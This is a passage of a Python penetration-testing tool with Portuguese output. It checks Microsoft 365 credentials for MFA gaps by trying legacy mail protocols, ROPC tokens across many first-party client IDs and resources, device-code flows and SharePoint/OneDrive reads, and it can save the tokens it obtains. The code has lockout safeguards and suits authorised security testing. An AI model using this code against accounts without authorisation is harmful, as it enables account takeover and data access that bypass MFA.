        msg = exc.smtp_error.decode("utf-8", "replace") if isinstance(exc.smtp_error, bytes) else str(exc.smtp_error)
        return "DENIED", "{} {}".format(exc.smtp_code, msg)
    except Exception as exc:  # noqa: BLE001
        return "ERROR", "{}: {}".format(type(exc).__name__, exc)


def legacy_imap(user, password, timeout):
    ctx = ssl.create_default_context()
    try:
        box = imaplib.IMAP4_SSL("outlook.office365.com", 993, ssl_context=ctx, timeout=timeout)
        box.login(user, password)
        box.logout()
        return "OK", "LOGIN aceito"
    except imaplib.IMAP4.error as exc:
        return "DENIED", str(exc)[:300]
    except Exception as exc:  # noqa: BLE001
        return "ERROR", "{}: {}".format(type(exc).__name__, exc)


def legacy_pop(user, password, timeout):
    ctx = ssl.create_default_context()
    try:
        box = poplib.POP3_SSL("outlook.office365.com", 995, context=ctx, timeout=timeout)
        box.user(user)
        box.pass_(password)
        box.quit()
        return "OK", "USER/PASS aceitos"
    except poplib.error_proto as exc:
        return "DENIED", str(exc)[:300]
    except Exception as exc:  # noqa: BLE001
        return "ERROR", "{}: {}".format(type(exc).__name__, exc)


def cmd_legacy(args):
    if not args.user:
        sys.exit("--user e obrigatorio no modo legacy.")
    password = get_password(args.user)

    # Preflight opcional, mas recomendado: 1 request, aborta se senha invalida.
    if not args.skip_preflight:
        print("[*] Preflight de credencial (1 tentativa)...")
        st, _, body = request_token(args.tenant, args.client_id, args.user, password,
                                    "https://graph.microsoft.com/.default", args.timeout)
        status, code, detail = classify(body)
        print("    HTTP {} | {} | {}".format(st, code, detail))
        if status == "BAD":
            print("\n[!] Senha invalida ou ROPC indisponivel. Abortando para nao arriscar lockout.")
            print("    Se a senha ja foi validada por outro canal, use --skip-preflight.")
            return 2
        jitter_sleep(args.delay)
    else:
        print("[!] Preflight ignorado por --skip-preflight.")

    checks = [
        ("EWS (Basic)", legacy_ews),
        ("Autodiscover (Basic)", legacy_autodiscover),
        ("ActiveSync (Basic)", legacy_eas),
        ("SMTP AUTH (587/STARTTLS)", legacy_smtp),
        ("IMAP (993)", legacy_imap),
        ("POP (995)", legacy_pop),
    ]
    print("\n[*] Protocolos legados")
    print("    {:<28} {:<10} {}".format("PROTOCOLO", "RESULTADO", "DETALHE"))
    print("    " + "-" * 100)
    results = []
    for name, fn in checks:
        try:
            if fn in (legacy_smtp, legacy_imap, legacy_pop):
                status, detail = fn(args.user, password, args.timeout)
                http = "-"
            else:
                st, hdrs, body = fn(args.user, password, args.timeout)
                http = st
                if name.startswith("EWS"):
                    ok = st == 200
                elif name.startswith("Autodiscover"):
                    ok = st == 200 and "Autodiscover" in body
                else:
                    ok = st == 200
                status = "OK" if ok else "DENIED"
                wa = hdrs.get("www-authenticate", "")
                detail = "HTTP {}{}".format(st, " | WWW-Authenticate: " + wa if wa else "")
            print("    {:<28} {:<10} {}".format(name, status, str(detail)[:120]))
            results.append({"protocol": name, "status": status, "http": http, "detail": str(detail)[:600]})
        except Exception as exc:  # noqa: BLE001
            print("    {:<28} {:<10} {}".format(name, "ERROR", "{}: {}".format(type(exc).__name__, exc)))
            results.append({"protocol": name, "status": "ERROR", "http": "-", "detail": str(exc)[:600]})
        jitter_sleep(min(args.delay, 2.0))

    print("\n[nota] OK em protocolo legado = senha aceita sem MFA nesse protocolo.")
    print("       DENIED com HTTP 401 pode ser basic auth desabilitado OU MFA/CA exigido;")
    print("       confirme pelo header WWW-Authenticate e pelos logs de sign-in do tenant.")
    if args.report:
        write_report(args.report, {"tenant": args.tenant, "user": args.user, "mode": "legacy",
                                   "recon": None, "results": [], "legacy": results})
    return 0


# ---------------------------------------------------------------------------
# devicecode
# ---------------------------------------------------------------------------
def cmd_devicecode(args):
    if not args.resource:
        sys.exit("--resource e obrigatorio (ex.: graph, arm, aadgraph, devops).")
    res = None
    for item in RESOURCES + EXTENDED_RESOURCES:
        if item["key"] == args.resource.lower():
            res = item
            break
    az = None
    if res and "{sp_host}" in res["scope"]:
        az = azmap_lookup(args.tenant, args.timeout, enabled=not args.no_azmap, quiet=True)
    scope = res["scope"].format(sp_host=sp_host_for(args.tenant, args.sharepoint_host, az)) if res else args.resource
    print("[*] Device code | tenant={} client={}".format(args.tenant, args.client_id))
    print("[*] Scope: {}".format(scope))
    st, _, body = post_form(
        DEVICECODE_URL.format(tenant=args.tenant),
        {"client_id": args.client_id, "scope": scope + " openid profile offline_access"},
        timeout=args.timeout,
    )
    try:
        dc = json.loads(body)
    except Exception:  # noqa: BLE001
        print("[!] Falha ao iniciar device code: HTTP {} {}".format(st, body[:300]))
        return 2
    if "user_code" not in dc:
        print("[!] Resposta inesperada: {}".format(body[:300]))
        return 2
    print("\n    Abra : {}".format(dc.get("verification_uri")))
    print("    Codigo: {}".format(dc.get("user_code")))
    print("\n    Se o navegador pedir MFA, este recurso esta protegido: cancele (Ctrl+C)")
    print("    e registre como MFA EXIGIDO. Se concluir sem MFA, o token sera emitido.\n")

    interval = int(dc.get("interval", 5))
    deadline = time.time() + int(dc.get("expires_in", 900))
    while time.time() < deadline:
        time.sleep(interval)
        st, _, body = post_form(
            TOKEN_URL.format(tenant=args.tenant),
            {
                "client_id": args.client_id,
                "grant_type": "urn:ietf:params:oauth:grant-type:device_code",
                "device_code": dc["device_code"],
            },
            timeout=args.timeout,
        )
        payload = {}
        try:
            payload = json.loads(body)
        except Exception:  # noqa: BLE001
            pass
        if payload.get("access_token"):
            print("[+] TOKEN EMITIDO sem MFA para {}".format(scope))
            print("    expires_in={}s scope={}".format(payload.get("expires_in"), payload.get("scope", "")[:200]))
            if payload.get("refresh_token"):
                print("    refresh_token presente: sim (nao exibido)")
            return 0
        err = payload.get("error", "")
        if err == "authorization_pending":
            continue
        if err == "slow_down":
            interval += 5
            continue
        if err in ("authorization_declined", "expired_token", "bad_verification_code"):
            print("[!] Fluxo encerrado: {}".format(err))
            return 2
        print("[!] Erro: {} | {}".format(err, str(payload.get("error_description", ""))[:300]))
        return 2
    print("[!] Device code expirou sem conclusao.")
    return 2


# ---------------------------------------------------------------------------
# spo
# ---------------------------------------------------------------------------
SPO_CHECKS = [
    ("web", "/_api/web"),
    ("site", "/_api/site"),
    ("subsites", "/_api/web/webs"),
    ("lists", "/_api/web/lists"),
    ("search", "/_api/search/query?querytext='*'&rowlimit=10"),
]


def spo_get(host, token, path, timeout):
    url = "https://{}{}".format(host, path)
    st, hdrs, body = http_request(
        url,
        headers={
            "Authorization": "Bearer " + token,
            "Accept": "application/json;odata=nometadata",
            "User-Agent": UA,
        },
        timeout=timeout,
    )
    return url, st, hdrs, body


def spo_snippet(path, st, body):
    if st == 401:
        return "token recusado pelo host (audience/host errado ou token invalido)"
    if st == 403:
        return "token valido, sem permissao neste endpoint"
    if st != 200:
        return "HTTP {}".format(st)
    try:
        data = json.loads(body)
    except Exception:  # noqa: BLE001
        return "HTTP 200 (resposta nao-JSON)"
    if path.rstrip("/") == "/_api/web":
        return "Title={} Url={}".format(data.get("Title"), data.get("Url"))
    if path.rstrip("/") == "/_api/site":
        return "Url={}".format(data.get("Url"))
    if isinstance(data, dict) and isinstance(data.get("value"), list):
        return "items={}".format(len(data["value"]))
    return "HTTP 200"


def cmd_spo(args):
    if not args.user:
        sys.exit("--user e obrigatorio no modo spo.")
    print("[*] SharePoint | tenant={} user={}".format(args.tenant, args.user))

    # host resolvido antes de pedir a senha: azmap nao precisa de credencial
    az = azmap_lookup(args.tenant, args.timeout, enabled=not args.no_azmap, quiet=True)
    if az:
        derived = azmap_hosts(az)
        print("[*] azmap.dev: tenant_name={} tenant_id={} brand={}".format(
            az.get("tenant_name"), az.get("tenant_id"), az.get("brand_name")))
        print("    org={} | spo={} | onedrive={}".format(
            derived["org"], derived["sharepoint"], derived["onedrive"]))
    elif not args.no_azmap:
        print("[!] azmap.dev sem resposta; tentando Graph/DNS.")
    host, origin = resolve_spo_host(args.tenant, args.sharepoint_host, None, args.timeout, az)
    if host:
        print("[*] Host do SharePoint: {} ({})".format(host, origin))

    password = get_password(args.user)
    graph_token = None
    if args.skip_preflight:
        print("[!] Preflight Graph ignorado por --skip-preflight.")
    else:
        print("\n[*] Preflight Graph (1 tentativa) para validar credencial...")
        st, _, body = request_token(args.tenant, args.client_id, args.user, password,
                                    "https://graph.microsoft.com/.default", args.timeout)
        status, code, detail = classify(body)
        print("    HTTP {} | {} | {}".format(st, code, detail))
        payload = parse_token(body)
        if payload:
            graph_token = payload["access_token"]
        if status == "BAD":
            print("\n[!] Credencial invalida/indisponivel. Abortando (evita lockout).")
            return 2
        jitter_sleep(args.delay)

    if not host:
        host, origin = resolve_spo_host(args.tenant, args.sharepoint_host, graph_token, args.timeout, az)
        print("\n[*] Host do SharePoint: {} ({})".format(host or "NAO ENCONTRADO", origin))
    if not host:
        print("    Candidatos testados: {}".format(", ".join(candidate_spo_hosts(args.tenant, az))))
        print("    Alternativas:")
        print("      - Graph: GET /v1.0/sites/root?$select=siteCollection -> siteCollection.hostname")
        print("      - SharePoint admin center: https://<prefixo>-admin.sharepoint.com")
        print("      - informe manualmente: --sharepoint-host <prefixo>.sharepoint.com")
        print("      - sem SharePoint provisionado, o 500011 e esperado (nao e lacuna)")
        return 2

    scope = "https://{}/.default".format(host)
    print("\n[*] Token para {}".format(scope))
    st, _, body = request_token(args.tenant, args.client_id, args.user, password, scope, args.timeout)
    status, code, detail = classify(body)
    print("    HTTP {} | {} | {}".format(st, code, detail))
    payload = parse_token(body)
    if not payload:
        if code == "AADSTS500011":
            print("\n[!] Resource principal inexistente para esse host.")
            print("    O SharePoint so aceita https://<prefixo>.sharepoint.com (site raiz)")
            print("    e https://<prefixo>-my.sharepoint.com (OneDrive). Dominio de e-mail nao serve.")
            print("    Confirme o hostname real via Graph /sites/root ou SharePoint admin center.")
        return 2

    token = payload["access_token"]
    results = [{"key": "sharepoint_token", "host": host, "scope": scope, "status": "TOKEN",
                "code": code, "detail": detail}]
    print("\n[*] Probes read-only em https://{}".format(host))
    print("    {:<10} {:<5} {}".format("ENDPOINT", "HTTP", "RESULTADO"))
    print("    " + "-" * 90)
    for name, path in SPO_CHECKS:
        url, st, hdrs, body = spo_get(host, token, path, args.timeout)
        snippet = spo_snippet(path, st, body)
        print("    {:<10} {:<5} {}".format(name, st, snippet[:100]))
        results.append({"key": name, "url": url, "status": st, "detail": snippet})
        jitter_sleep(min(args.delay, 1.5))

    if args.onedrive:
        prefix = host[: -len(".sharepoint.com")] if host.endswith(".sharepoint.com") else host.split(".")[0]
        od_host = prefix + "-my.sharepoint.com"
        od_scope = "https://{}/.default".format(od_host)
        print("\n[*] OneDrive | {} | {}".format(od_host, od_scope))
        st, _, body = request_token(args.tenant, args.client_id, args.user, password, od_scope, args.timeout)
        status, code, detail = classify(body)
        print("    HTTP {} | {} | {}".format(st, code, detail))
        payload = parse_token(body)
        if payload:
            for name, path in (("me", "/_api/v2.0/me"), ("drive", "/_api/v2.0/me/drive/root/children")):
                url, st, hdrs, body = spo_get(od_host, payload["access_token"], path, args.timeout)
                snippet = spo_snippet(path, st, body)
                print("    {:<10} {:<5} {}".format(name, st, snippet[:100]))
                results.append({"key": "onedrive_" + name, "url": url, "status": st, "detail": snippet})
                jitter_sleep(min(args.delay, 1.5))

    print("\n[*] Leitura do resultado")
    print("    token emitido + web 200  => acesso real ao site raiz sem MFA (achado)")
    print("    token 50076              => MFA/CA barrou o SharePoint")
    print("    token 500011             => host errado ou SPO nao provisionado")
    print("    web 401 com token        => audience/host incorreto")
    print("    web 403 com token        => token valido, sem permissao no site")

    if args.report:
        write_report(args.report, {"tenant": args.tenant, "user": args.user, "mode": "spo",
                                   "azmap": az, "host": host, "host_source": origin,
                                   "scope": scope, "results": results})
    return 0


# ---------------------------------------------------------------------------
# check-all
# ---------------------------------------------------------------------------
# Clientes publicos first-party (FOCI). Fonte: known-foci-clients.csv do
# Secureworks e "Verify first-party Microsoft applications in sign-in reports"
# (learn.microsoft.com). Cada um e um service principal distinto: muda o
# "client app" avaliado pela CA e o conjunto de permissoes pre-consentidas.
CLIENTS = [
    {"id": "d3590ed6-52b3-4102-aeff-aad2292ab01c", "label": "Microsoft Office", "note": "desktop, escopos amplos"},
    {"id": "04b07795-8ddb-461a-bbee-02f9e1bf7b46", "label": "Azure CLI", "note": "FOCI"},
    {"id": "1950a258-227b-4e31-a9cf-717495945fc2", "label": "Azure PowerShell", "note": "FOCI"},
    {"id": "1fec8e78-bcec-4aaf-ab1b-5451cc387264", "label": "Microsoft Teams", "note": "FOCI"},
    {"id": "27922004-5251-4030-b22d-91ecd9a37ea4", "label": "Outlook Mobile", "note": "FOCI"},
    {"id": "ab9b8c07-8f02-4f72-87fa-80105867a763", "label": "OneDrive SyncEngine", "note": "FOCI"},
    {"id": "872cd9fa-d31f-45e0-9eab-6e460a02d1f1", "label": "Visual Studio", "note": "FOCI"},
    {"id": "af124e86-4e96-495a-b70a-90f90ab96707", "label": "OneDrive iOS", "note": "FOCI"},
    {"id": "00b41c95-dab0-4487-9791-b9d2c32c80f2", "label": "Office 365 Management", "note": "FOCI"},
    {"id": "26a7ee05-5602-4d76-a7ba-eae8b7b67941", "label": "Windows Search", "note": "FOCI"},
    {"id": "4813382a-8fa7-425e-ab75-3b753aab3abb", "label": "Microsoft Authenticator", "note": "FOCI, ROPC tende a falhar"},
]

# Audiences no formato v1 (resource=), que e um caminho de emissao distinto do scope= v2.
RESOURCE_V1 = {
    "graph": "https://graph.microsoft.com",
    "aadgraph": "https://graph.windows.net",
    "arm": "https://management.azure.com/",
    "exchange": "https://outlook.office365.com",
    "sharepoint": "https://{sp_host}",
    "devops": "499b84ac-1321-427f-aa17-267ca6975798",
    "outlook_rest": "https://outlook.office.com",
    "asm": "https://management.core.windows.net",
    "teams": "https://api.spaces.skype.com",
}

CANARY_KEYS = ["graph", "exchange", "arm", "aadgraph", "sharepoint", "devops"]
RANK = {"TOKEN": 4, "MFA": 3, "BLOCKED": 2, "OTHER": 1, "BAD": 0}
STATUS_TAG = {"TOKEN": "[+] TOKEN", "MFA": "[-] MFA", "BLOCKED": "[-] CA",
              "OTHER": "[?] outros", "BAD": "[!] falha"}


def short_target(scope):
    """Encurta o alvo para caber na coluna: tira https:// e /.default."""
    s = scope or ""
    if s.endswith("/.default"):
        s = s[: -len("/.default")]
    for prefix in ("https://", "http://"):
        if s.startswith(prefix):
            s = s[len(prefix):]
    return s


def short_clients(names, limit=3):
    names = sorted(set(names))
    if len(names) <= limit:
        return ", ".join(names)
    return "{} e +{} (todos os {} clientes)".format(", ".join(names[:limit]), len(names) - limit, len(names))


def upn_plausible(user):
    if not user or user.count("@") != 1:
        return False
    local, domain = user.split("@")
    if not local or " " in local or "." not in domain:
        return False
    return True


def cmd_check_all(args):
    if args.skip_preflight:
        sys.exit("--check-all exige o preflight: ele e o gate que impede lockout ao multiplicar tentativas.")
    if not args.user:
        sys.exit("--user <upn> e obrigatorio no check-all.")
    tenant = args.tenant
    user = args.user
    sp_host = sp_host_for(tenant, args.sharepoint_host)

    clients = list(CLIENTS)
    if args.client_ids:
        for cid in [c.strip() for c in args.client_ids.split(",") if c.strip()]:
            if not any(c["id"].lower() == cid.lower() for c in clients):
                clients.append({"id": cid, "label": "custom", "note": "--client-ids"})
    primary = args.client_id
    resources = list(RESOURCES) + list(EXTENDED_RESOURCES)
    by_key = {r["key"]: r for r in resources}
    canaries = [k for k in CANARY_KEYS if k in by_key]
    v1_keys = [k for k in RESOURCE_V1 if k in by_key]

    # graph e coberto pelo preflight, entao a fase 2 gasta len(resources) - 1.
    # O legado nao entra no contador de tokens (sao requisicoes de protocolo).
    est_tokens = 1 + (len(resources) - 1) + len(clients) * len(canaries) + len(v1_keys)
    est_legacy = 0 if args.skip_legacy else 6
    print("[*] CHECK-ALL | tenant={} user={}".format(tenant, user))
    print("[*] Clientes: {} | Recursos: {} | Canarios: {} | v1: {}".format(
        len(clients), len(resources), len(canaries), len(v1_keys)))

    if args.dry_run:
        print("\n[*] Plano (nenhuma requisicao sera enviada)")
        print("    0. recon publico            : azmap + getuserrealm + OpenID (3 req)")
        print("    1. preflight (gate)         : 1 ROPC Graph com {}".format(primary))
        print("    2. matriz v2 (scope)        : {} recursos x cliente primario".format(len(resources)))
        for res in resources:
            print("         - {:<14} {}".format(res["key"], res["scope"].format(sp_host=sp_host)))
        print("    3. varredura client-id      : {} clientes x {} canarios".format(len(clients), len(canaries)))
        for cli in clients:
            print("         - {:<26} {} ({})".format(cli["label"][:26], cli["id"], cli["note"]))
        print("    4. endpoint v1 (resource=)  : {}".format(", ".join(v1_keys)))
        print("    5. protocolos legados       : EWS, Autodiscover, EAS, SMTP, IMAP, POP")
        print("    6. device code              : {}".format("1 fluxo interativo" if args.devicecode else "desativado (use --devicecode)"))
        print("\n    budget estimado: ~{} requisicoes de token + {} de legado = {} | teto: {} | delay: {:.1f}s".format(
            est_tokens, est_legacy, est_tokens + est_legacy, args.max_requests, args.delay))
        print("    [i] o host do SharePoint em runtime vem do azmap tenant_name")
        print("\n[dry-run] Nenhuma requisicao enviada.")
        return 0

    if not upn_plausible(user):
        print("\n[!] UPN invalido: {}".format(user))
        print("    Informe um UPN real do tenant. Um UPN inexistente retorna 50034 e aborta no preflight.")
        return 2

    # ---------- 0. recon ----------
    print("\n[0] Recon publico")
    st, _, body = http_request(
        REALM_URL + "?" + urllib.parse.urlencode({"login": "probe@" + tenant, "json": "1"}),
        timeout=args.timeout)
    realm = {}
    try:
        realm = json.loads(body)
    except Exception:  # noqa: BLE001
        pass
    if realm:
        print("    NameSpaceType : {}".format(realm.get("NameSpaceType")))
        print("    CloudInstance : {}".format(realm.get("CloudInstanceName")))
        print("    Federation    : {}".format(realm.get("FederationBrandName") or "-"))
    else:
        print("    [!] getuserrealm HTTP {} (tenant invalido?)".format(st))

    az = azmap_lookup(tenant, args.timeout, enabled=not args.no_azmap, quiet=True)
    if az:
        derived = azmap_hosts(az)
        sp_host = sp_host_for(tenant, args.sharepoint_host, az)
        print("    tenant_name   : {} (tenant_id {})".format(az.get("tenant_name"), az.get("tenant_id")))
        print("    sharepoint    : {}".format(derived["sharepoint"]))
        print("    onedrive      : {}".format(derived["onedrive"]))
        for res in resources:
            if "{sp_host}" in res["scope"]:
                res["scope"] = res["scope"].format(sp_host=sp_host)
    else:
        print("    [!] azmap indisponivel; SharePoint por heuristica ({})".format(sp_host))
        for res in resources:
            if "{sp_host}" in res["scope"]:
                res["scope"] = res["scope"].format(sp_host=sp_host)

    password = get_password(user)
    ctx = {"tenant": tenant, "user": user, "password": password, "timeout": args.timeout,
           "delay": args.delay, "max_requests": args.max_requests, "requests": 0,
           "results": [], "tokens": {}, "abort": None, "bad": 0, "sp_host": sp_host}

    # ---------- 1. preflight ----------
    print("\n[1] Preflight (gate) - 1 tentativa")
    payload = attempt_token(ctx, primary, "Microsoft Office", "https://graph.microsoft.com/.default", "graph", "v2", force=True)
    last = ctx["results"][-1] if ctx["results"] else {}
    code = last.get("code")
    status = last.get("status")

    # O gate e a CREDENCIAL, nao o token. 50076/50079/50158/53003 significam que a
    # senha esta correta e so o MFA/CA barrou aquele recurso: e exatamente o cenario
    # que este teste investiga, entao a varredura continua.
    if ctx["abort"] or status == "BAD":
        print("\n[!] Preflight reprovou a credencial ({}). Abortando antes de multiplicar tentativas.".format(code))
        if code in ("AADSTS50126", "AADSTS50034"):
            print("    Senha ou UPN invalidos. Confirme a credencial antes de repetir.")
        elif code == "AADSTS50053":
            print("    Conta em smart lockout. Aguarde o lockout expirar.")
        print("    Total de requisicoes de senha enviadas: {}".format(ctx["requests"]))
        if args.report:
            write_report(args.report, {"tenant": tenant, "user": user, "mode": "check-all",
                                       "azmap": az, "aborted": "preflight", "results": ctx["results"],
                                       "legacy_authoritative": args.legacy_authoritative})
        return 2

    if payload:
        print("    -> credencial valida E token emitido sem MFA")
    else:
        print("    -> credencial VALIDA; MFA/CA barrou apenas o Graph ({}).".format(code))
        print("       Seguindo para os outros recursos e protocolos: e aqui que mora a lacuna.")

    # ---------- 2. matriz v2 ----------
    print("\n[2] Matriz v2 (scope) - cliente {}".format(primary))
    for res in resources:
        if res["key"] == "graph":
            continue  # coberto pelo preflight
        attempt_token(ctx, primary, "Microsoft Office", res["scope"], res["key"], "v2")
        if ctx["abort"]:
            break

    # ---------- 3. varredura de client-id ----------
    if not ctx["abort"]:
        print("\n[3] Varredura client-id x canarios")
        print("    {:<26} {:<30} {}".format("CLIENTE", "CANARIO", "RESULTADO"))
        print("    " + "-" * 88)
        for cli in clients:
            if ctx["abort"]:
                break
            for key in canaries:
                res = by_key[key]
                scope = res["scope"]
                before = len(ctx["results"])
                attempt_token(ctx, cli["id"], cli["label"], scope, key, "v2", quiet=True)
                got = ctx["results"][before:] if len(ctx["results"]) > before else []
                if got:
                    r = got[-1]
                    print("    {:<26} {:<30} {} {}".format(cli["label"][:26], key, STATUS_TAG.get(r["status"], "?"), r["code"]))
                if ctx["abort"]:
                    break

    # ---------- 4. endpoint v1 ----------
    if not ctx["abort"]:
        print("\n[4] Endpoint v1 (resource=) - caminho de emissao distinto")
        for key in v1_keys:
            if ctx["abort"]:
                break
            raw = RESOURCE_V1[key]
            resource = raw.format(sp_host=sp_host) if "{sp_host}" in raw else raw
            attempt_token(ctx, primary, "Microsoft Office", resource, key, "v1")

    # ---------- 5. legados ----------
    legacy_results = []
    if not ctx["abort"] and not args.skip_legacy:
        print("\n[5] Protocolos legados")
        legacy_results = run_legacy_checks(user, password, args.timeout, args.delay)

    # ---------- 6. device code ----------
    dc_result = None
    if not ctx["abort"] and args.devicecode:
        print("\n[6] Device code (interativo)")
        print("    Requer concluir o login no navegador. Se pedir MFA, o recurso esta protegido.")
        dc_result = devicecode_probe(tenant, primary, "https://graph.microsoft.com/.default", args.timeout)

    # ---------- probes ----------
    probe_results = []
    if args.probe and ctx["tokens"]:
        print("\n[*] Probes read-only com os tokens obtidos")
        seen = set()
        for (cid, key), token in ctx["tokens"].items():
            if key in seen:
                continue
            res = by_key.get(key)
            if not res or not res.get("probes"):
                continue
            seen.add(key)
            print("    [{}]".format(res["label"]))
            for probe in run_probes(res, token, tenant, sp_host, args.timeout):
                flag = "OK " if probe["ok"] else "no "
                print("      {} {:<3} {} {}".format(flag, probe["http"], probe["url"][:80], probe["snippet"]))
                probe_results.append({"resource": key, **probe})
                jitter_sleep(min(args.delay, 1.5))

    # ---------- resumo ----------
    print_summary(ctx, legacy_results)

    if args.save_tokens and ctx["tokens"]:
        path = os.path.expanduser(args.save_tokens)
        out = {"tenant": tenant, "user": user, "obtained_at": now_utc(),
               "tokens": [{"client_id": c, "resource": k, "access_token": v}
                          for (c, k), v in ctx["tokens"].items()]}
        with open(path, "w", encoding="utf-8") as fh:
            json.dump(out, fh)
        os.chmod(path, 0o600)
        print("\n[*] Tokens salvos em {} (0600). Apague ao final do teste.".format(path))

    if args.report:
        write_report(args.report, {"tenant": tenant, "user": user, "mode": "check-all",
                                   "azmap": az, "sharepoint_host": sp_host,
                                   "requests": ctx["requests"], "aborted": ctx["abort"],
                                   "results": ctx["results"], "legacy": legacy_results,
                                   "devicecode": dc_result, "probes": probe_results,
                                   "legacy_authoritative": args.legacy_authoritative})
    return 0


def attempt_token(ctx, client_id, client_label, scope, resource_key, endpoint="v2", force=False, quiet=False):
    """Uma tentativa de token com budget, abort e registro. Retorna payload ou None."""
    if ctx["abort"] or (not force and ctx["requests"] >= ctx["max_requests"]):
        return None
    if endpoint == "v1":
        st, _, body = post_form(
            LOGIN + "/" + ctx["tenant"] + "/oauth2/token",
            {"client_id": client_id, "grant_type": "password", "username": ctx["user"],
             "password": ctx["password"], "resource": scope},
            timeout=ctx["timeout"])
        shown = "resource=" + scope
    else:
        st, _, body = request_token(ctx["tenant"], client_id, ctx["user"], ctx["password"], scope, ctx["timeout"])
        shown = "scope=" + scope
    ctx["requests"] += 1
    status, code, detail = classify(body)
    payload = parse_token(body)
    if payload:
        status = "TOKEN"
        detail = "token emitido sem MFA"
        ctx["tokens"][(client_id, resource_key)] = payload["access_token"]
    rec = {"client_id": client_id, "client": client_label, "resource": resource_key,
           "endpoint": endpoint, "target": scope, "http": st, "status": status,
           "code": code, "detail": detail}
    ctx["results"].append(rec)
    if not quiet:
        prefix = "resource=" if endpoint == "v1" else ""
        print("    {:<14} {:<46} {} {}".format(
            resource_key, (prefix + short_target(scope))[:46], STATUS_TAG.get(status, "?"), code))
    if code == "AADSTS50053":
        ctx["abort"] = "smart lockout (AADSTS50053)"
        print("\n[!] Smart lockout detectado. Abortando imediatamente.")
    elif status == "BAD":
        ctx["bad"] += 1
        if ctx["bad"] >= 2:
            ctx["abort"] = "2 falhas de credencial consecutivas"
            print("\n[!] Duas falhas de credencial seguidas. Abortando para evitar bloqueio.")
    else:
        ctx["bad"] = 0
    jitter_sleep(ctx["delay"])
    return payload


def run_legacy_checks(user, password, timeout, delay):
    """Roda os protocolos legados e devolve os resultados."""
    checks = [
        ("EWS (Basic)", legacy_ews),
        ("Autodiscover (Basic)", legacy_autodiscover),
        ("ActiveSync (Basic)", legacy_eas),
        ("SMTP AUTH (587/STARTTLS)", legacy_smtp),
        ("IMAP (993)", legacy_imap),
        ("POP (995)", legacy_pop),
    ]
    print("    {:<28} {:<10} {}".format("PROTOCOLO", "RESULTADO", "DETALHE"))
    print("    " + "-" * 100)
    results = []
    for name, fn in checks:
        try:
            if fn in (legacy_smtp, legacy_imap, legacy_pop):
                status, detail = fn(user, password, timeout)
            else:
                st, hdrs, body = fn(user, password, timeout)
                status = "OK" if st == 200 else "DENIED"
                wa = hdrs.get("www-authenticate", "")
                detail = "HTTP {}{}".format(st, " | " + wa if wa else "")
        except Exception as exc:  # noqa: BLE001
            status, detail = "ERROR", "{}: {}".format(type(exc).__name__, exc)
        print("    {:<28} {:<10} {}".format(name, status, str(detail)[:110]))
        results.append({"protocol": name, "status": status, "detail": str(detail)[:600]})
        jitter_sleep(min(delay, 2.0))
    return results


def devicecode_probe(tenant, client_id, scope, timeout):
    """Device code nao interativo: inicia o fluxo e devolve o codigo para o usuario."""
    st, _, body = post_form(DEVICECODE_URL.format(tenant=tenant),
                            {"client_id": client_id, "scope": scope + " openid profile offline_access"},
                            timeout=timeout)
    try:
        dc = json.loads(body)
    except Exception:  # noqa: BLE001
        return {"error": "resposta invalida", "http": st}
    if "user_code" not in dc:
        return {"error": dc.get("error_description") or "sem user_code", "http": st}
    print("    Abra : {}".format(dc.get("verification_uri")))
    print("    Codigo: {}".format(dc.get("user_code")))
    print("    (conclua no navegador; se pedir MFA, o recurso esta protegido)")
    return {"verification_uri": dc.get("verification_uri"), "user_code": dc.get("user_code"),
            "expires_in": dc.get("expires_in")}


def print_summary(ctx, legacy_results):
    results = ctx["results"]
    print("\n[*] RESUMO")
    print("    requisicoes de token: {} (teto {})".format(ctx["requests"], ctx["max_requests"]))
    if ctx["abort"]:
        print("    ABORTADO: {}".format(ctx["abort"]))

    gaps = [r for r in results if r["status"] == "TOKEN"]
    mfa = sorted({r["resource"] for r in results if r["status"] == "MFA"})
    blocked = sorted({r["resource"] for r in results if r["status"] == "BLOCKED"})
    other = sorted({r["resource"] for r in results if r["status"] == "OTHER"})

    if gaps:
        print("\n    [+] LACUNAS (token emitido sem MFA)")
        seen = {}
        for r in gaps:
            seen.setdefault(r["resource"], []).append(r["client"])
        for key, who in seen.items():
            print("        {:<14} {}".format(key, short_clients(who)))
    else:
        print("\n    [+] Nenhum token emitido: a CA cobriu todos os recursos testados.")

    print("    [-] MFA exigido     : {}".format(", ".join(mfa) or "-"))
    print("    [-] Bloqueado por CA: {}".format(", ".join(blocked) or "-"))
    print("    [?] Outros          : {}".format(", ".join(other) or "-"))

    if legacy_results:
        ok = [r["protocol"] for r in legacy_results if r["status"] == "OK"]
        print("    [legado] aceitou senha: {}".format(", ".join(ok) or "nenhum"))

    if gaps:
        print("\n    [!] Token nao prova acesso a dados: rode com --probe para ler /me, /users,")
        print("        /subscriptions, EWS etc. e so entao trate como achado.")


# Preflight AADSTS codes that PROVE the credential is wrong (not merely blocked
# by MFA/CA): invalid username/password and unknown user. A locked account
# (50053), expired (50055) or disabled (50057) account is NOT a false positive —
# the password may well be right — so those are left out deliberately.
# Codes that conclusively prove the password is WRONG (so the original finding was
# a false positive). Deliberately excludes "valid password, unusable account"
# codes — 50055 (expired), 50057 (disabled), 50053 (smart lockout) — where the
# credential is real and must NOT be flagged a false positive.
INVALID_CREDENTIAL_CODES = {"AADSTS50126", "AADSTS50034"}


def compute_verdict(data):
    """Derive the machine-readable verdict from a run's results.

    Returns a dict with:
      false_positive   - the credential is wrong (invalid password / unknown user)
      credential_valid - the password is valid (a token, MFA or CA-block signal)
      mfa_bypass       - valid AND at least one channel accepted the password
                         without completing MFA (a token issued without MFA, or a
                         legacy protocol that accepted the login)
      token_gaps       - resources that issued a token without MFA
      legacy_accepted  - legacy protocols that accepted the password
      preflight_codes  - AADSTS code(s) of the first/preflight attempt
    """
    results = data.get("results") or []
    legacy = data.get("legacy") or []

    statuses = [r.get("status") for r in results]
    codes = [r.get("code") for r in results if r.get("code") and r.get("code") != "-"]

    has_valid_signal = any(s in ("TOKEN", "MFA", "BLOCKED") for s in statuses)
    # An issued token is unforgeable proof of a valid password AND a real MFA bypass;
    # it overrides every other signal (including the per-client legacy policy).
    has_token = any(s == "TOKEN" for s in statuses)
    # Rule: if this verification concludes the credential is INVALID (a wrong
    # password / unknown-user signal, whether in the preflight or any later
    # attempt), the record is automatically a false positive. A BAD status from an
    # expired/disabled/locked account is NOT invalid (the password is correct), and
    # a run with no conclusive signal at all stays inconclusive (neither valid nor
    # false positive) rather than being wrongly flagged.
    invalid_oauth = any(r.get("code") in INVALID_CREDENTIAL_CODES for r in results)
